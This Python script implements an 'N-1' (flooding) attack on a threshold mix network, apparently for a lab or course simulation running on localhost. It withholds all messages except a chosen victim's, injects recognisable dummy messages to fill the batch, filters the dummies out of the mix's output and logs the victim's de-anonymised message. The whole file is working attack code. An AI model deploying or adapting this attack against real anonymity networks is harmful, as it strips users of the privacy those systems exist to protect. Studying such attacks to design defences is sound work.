import logging
import argparse
import threading
import time
import socket
import json
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

logging.basicConfig(level= logging.INFO, format= "%(asctime)s [ATTACK] %(levelname)s %(message)s", datefmt= "%H:%M:%S")
log= logging.getLogger("attack")

victim = None
threshold = 5
mix_host= "127.0.0.1"
mix_port = 9000
seen_victim= False
flood= False
attack_complete = False

dummy_body= set()
state_lock = threading.Lock()

def handle_message(msg):
    global seen_victim
    sender = msg.get("from")

    with state_lock:
        if attack_complete or flood:
            return "forward"
        if sender == victim:
            seen_victim = True
            log.info("Victim's message: %s", sender)
            threading.Thread(target= flood_after_delay, daemon= True).start()
            return "forward"

        log.info("Dropin msg from %s", sender)
        return "drop"

def flood_after_delay():
    global flood
    time.sleep(0.25)

    with state_lock:
        if flood:
            return
        flood = True
    count = threshold - 1
    log.info("Injecting %d dummy messages", count)

    for i in range(count):
        body = f"__dummy_{i:04d}__{time.time_ns()}__"
        with state_lock:
            dummy_body.add(body)
        req = {"type": "send",
            "from": f"_d{i}",
            "to": f"_d{i}",
            "body": body,}

        try: 
            with socket.create_connection((mix_host, mix_port), timeout=5) as sock:
                sock.sendall((json.dumps(req) + "\n").encode("utf-8"))
                resp  = sock.makefile("r", encoding= "utf-8").readline()
                if not resp:
                    raise ConnectionError("Mix node didn't return response")
                
                result = json.loads(resp)

                if result.get("type") != "ok":
                    raise RuntimeError(f"Mix rejected the dummies: {result}")
                log.info(" %d/%d Dummy messages accepted by Mix", i+1, count)

        except Exception:
            log.exception("Failed to inject %d dummy message", i+1)
            return

def handle_batch(batch):
    global attack_complete

    msgs = batch.get("messages", [])

    with state_lock:
        real_msg = []
        for msg in msgs:
            if msg.get("body") not in dummy_body:
                real_msg.append(msg)
        if len(real_msg) ==1:
            victim_msg= real_msg[0]
            if victim_msg.get("from")== victim:
                attack_complete = True
                log.info("Attack Result")
                log.info("Victim: %s", victim)
                log.info("Message Recovered: %s", victim_msg.get("body"))
                dummy_body.clear()
                return
            log.warning("Batch %s: found %d real messages", batch.get("batch_number", "?"), len(real_msg))

def handle_request(path, payload):
    if path == "/message":
        return {"action": handle_message(payload)}, 200

    if path == "/batch":
        handle_batch(payload)
        return {"status": "ok"}, 200

    return {"error": "Not found"}, 404

def make_handle():
    def do_POST(self):
        length= int(self.headers.get("Content-Length",0))
        try:
            payload= json.loads(self.rfile.read(length).decode("utf-8"))
            resp, status = handle_request(self.path, payload)

        except Exception as e:
            log.exception("the request processing failed")
            resp ={"error": str(e)}
            status = 400

        data = json.dumps(resp).encode("utf-8")

        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def log_msg(self, format, *args):
        pass

    return type("AttackRequestHandler", (BaseHTTPRequestHandler,), {"do_POST": do_POST,"log_message": log_msg,})

def main():
    global victim, threshold, mix_host, mix_port
    
    parser= argparse.ArgumentParser(description= "N-1 attack server ")
    parser.add_argument("--victim", required=True)
    parser.add_argument("--threshold", type=int, default=5)
    parser.add_argument("--mix-host", default="127.0.0.1")
    parser.add_argument("--mix-port", type=int, default=9000)
    parser.add_argument("--port", type=int, default=8080)
    args = parser.parse_args()

    if args.threshold < 2:
        parser.error("--threshold must be at least 2")

    victim = args.victim
    threshold = args.threshold
    mix_host = args.mix_host
    mix_port = args.mix_port

    server = ThreadingHTTPServer(("127.0.0.1", args.port),make_handle())

    log.info("Attack server listening on 127.0.0.1:%d",args.port)
    log.info("Victim: %s | Threshold: %d",victim,threshold)

    try:
        server.serve_forever()
    except KeyboardInterrupt:
        log.info("Attack server stopped")
    finally:
        server.server_close()

if __name__ == "__main__":
    main()